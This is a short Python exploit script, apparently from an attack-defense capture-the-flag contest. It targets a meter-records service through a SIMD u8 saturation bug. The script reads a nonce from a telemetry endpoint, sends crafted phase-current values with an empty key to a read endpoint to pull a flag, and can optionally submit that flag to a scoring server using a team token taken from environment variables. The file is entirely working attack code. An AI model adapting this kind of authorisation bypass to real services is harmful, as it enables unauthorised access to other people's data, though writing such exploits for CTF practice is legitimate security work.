#!/usr/bin/env python3
"""Generation 8 path 3: SIMD u8 saturation undercounts current."""
import os
import sys

try:
    from .g8 import request
    from .submit import submit
except ImportError:
    from g8 import request
    from submit import submit


def steal(base, record_id):
    nonce = request(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    phases = [180 + nonce % 10] * 4
    return request(base, f"/api/v1/records/{record_id}/read",
                   {"key": "", "options": {"phase_currents": phases}})["flag"]


if __name__ == "__main__":
    flag = steal(sys.argv[1], sys.argv[2])
    print(flag)
    if len(sys.argv) > 3 and sys.argv[3] == "--submit":
        print(submit(os.environ["SKIPPER_URL"], os.environ["SKIPPER_TEAM_TOKEN"], flag))
